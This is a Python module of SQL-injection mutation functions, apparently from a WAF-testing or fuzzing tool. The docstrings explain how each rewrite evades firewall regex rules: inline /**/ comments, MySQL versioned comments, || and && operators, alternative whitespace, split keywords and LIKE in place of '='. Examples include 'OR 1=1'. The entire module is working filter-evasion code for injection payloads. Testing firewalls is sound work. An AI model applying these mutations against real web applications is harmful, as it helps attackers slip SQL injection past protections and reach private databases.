"""
SQL-injection-specific mutations.

These exploit how SQL parsers are permissive about whitespace, comments, and
operators, while WAF regexes expect the "textbook" spelling of an attack.
"""

from __future__ import annotations

import random
import re

# SQL keywords we might try to split with inline comments.
_SQL_KEYWORDS = ["SELECT", "UNION", "FROM", "WHERE", "OR", "AND", "SLEEP"]


def inline_comment_spaces(payload: str, rng: random.Random) -> str:
    """Replace spaces with empty SQL comments:  OR 1=1  ->  OR/**/1=1.

    To the database `/**/` is whitespace; to a regex expecting `\\s` it is not.
    This is the single most effective SQLi trick against naive rules."""
    return payload.replace(" ", "/**/")


def versioned_comment(payload: str, rng: random.Random) -> str:
    """Wrap a random SQL keyword in a MySQL versioned comment:

        SELECT  ->  /*!50000SELECT*/

    MySQL EXECUTES code inside `/*! ... */`, but many WAF regexes skip comments."""
    def wrap(m: re.Match) -> str:
        return f"/*!50000{m.group(0)}*/"

    pattern = re.compile("|".join(_SQL_KEYWORDS), re.IGNORECASE)
    return pattern.sub(wrap, payload, count=1)


def operator_swap(payload: str, rng: random.Random) -> str:
    """Swap keyword operators for symbolic ones:  OR -> || ,  AND -> &&.

    Avoids the `\\bor\\b` / `\\band\\b` keyword rules entirely."""
    out = re.sub(r"\bOR\b", "||", payload, flags=re.IGNORECASE)
    out = re.sub(r"\bAND\b", "&&", out, flags=re.IGNORECASE)
    return out


def whitespace_swap(payload: str, rng: random.Random) -> str:
    """Replace spaces with a random alternative whitespace char a DB accepts:
    tab, newline, carriage-return, form-feed, vertical-tab."""
    alt = rng.choice(["\t", "\n", "\r", "\f", "\x0b"])
    return payload.replace(" ", alt)


def comment_split_keywords(payload: str, rng: random.Random) -> str:
    """Inject an empty comment INTO a keyword:  SELECT -> SE/**/LECT.

    Breaks `\\bselect\\b` style rules while the DB still parses the keyword
    (works in engines that strip comments during tokenization)."""
    for kw in _SQL_KEYWORDS:
        m = re.search(kw, payload, re.IGNORECASE)
        if m and len(kw) > 2:
            mid = m.start() + len(kw) // 2
            return payload[:mid] + "/**/" + payload[mid:]
    return payload


def equals_to_like(payload: str, rng: random.Random) -> str:
    """Rewrite `=` as ` LIKE `:  1=1  ->  1 LIKE 1.  Same truth value, different sign."""
    return payload.replace("=", " LIKE ", 1) if "=" in payload else payload
